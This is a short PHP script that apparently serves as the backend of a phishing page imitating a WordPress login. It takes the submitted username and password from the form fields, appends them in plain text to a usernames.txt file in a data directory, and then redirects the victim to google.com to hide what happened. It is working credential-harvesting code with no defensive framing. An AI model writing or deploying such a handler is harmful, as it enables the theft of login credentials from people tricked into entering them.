<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }


file_put_contents(pretext_data_dir() . "/usernames.txt", "Wordpress Username: " . $_POST['log'] . " Pass: " . $_POST['pwd'] . "\n", FILE_APPEND | LOCK_EX);
header('Location: https://google.com');
exit();
?>